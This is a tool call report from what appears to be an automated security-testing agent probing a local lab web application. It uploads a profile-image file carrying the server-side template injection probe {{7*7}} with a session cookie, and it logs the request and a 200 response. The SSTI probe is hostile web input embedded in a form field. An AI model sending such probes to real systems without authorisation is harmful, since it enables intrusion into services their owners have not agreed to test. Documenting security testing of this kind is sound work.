# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EL8TYldNjRjeaSkMfSCd6IKqql

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------SSTIBoundary
    Content-Disposition: form-data; name="name"

    John
    ------SSTIBoundary
    Content-Disposition: form-data; name="lastname"

    Doe
    ------SSTIBoundary
    Content-Disposition: form-data; name="email"

    john@example.com
    ------SSTIBoundary
    Content-Disposition: form-data; name="loan_amount"

    10000.0
    ------SSTIBoundary
    Content-Disposition: form-data; name="loan_term_months"

    60
    ------SSTIBoundary
    Content-Disposition: form-data; name="monthly_payment"

    212.47
    ------SSTIBoundary
    Content-Disposition: form-data; name="image_profile"; filename="ssti_test.html"
    Content-Type: text/html

    {{7*7}}
    ------SSTIBoundary--
content-type: multipart/form-data; boundary=----SSTIBoundary
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: success
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (985 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=----SSTIBoundary
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 646

------SSTIBoundary
Content-Disposition: form-data; name="name"

John
------SSTIBoundary
Content-Disposition: form-data; name="lastname"

Doe
------SSTIBoundary
Content-Disposition: form-data; name="email"

john@example.com
------SSTIBoundary
Content-Disposition: form-data; name="loan_amount"

10000.0
------SSTIBoundary
Content-Disposition: form-data; name="loan_term_months"

60
------SSTIBoundary
Content-Disposition: form-data; name="monthly_payment"

212.47
------SSTIBoundary
Content-Disposition: form-data; name="image_profile"; filename="ssti_test.html"
Content-Type: text/html

{{7*7}}
------SSTIBoundary--

[info] remote 127.0.0.1:32788 is open
[info] dns: 186ns, connect: 151.145µs, server: 13.950032ms, total: 14.986057ms
[info] response: HTTP/1.1 200 OK (body size: 5247)
[info] request packet [size:985] saved to /home/djx/yakit-projects/temp/http-request-1265193785.txt
[info] response packet [size:5491] saved to /home/djx/yakit-projects/temp/http-response-2050644871.txt
[info] response packet too large (5491 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: success
``````````

## STDERR

(empty)
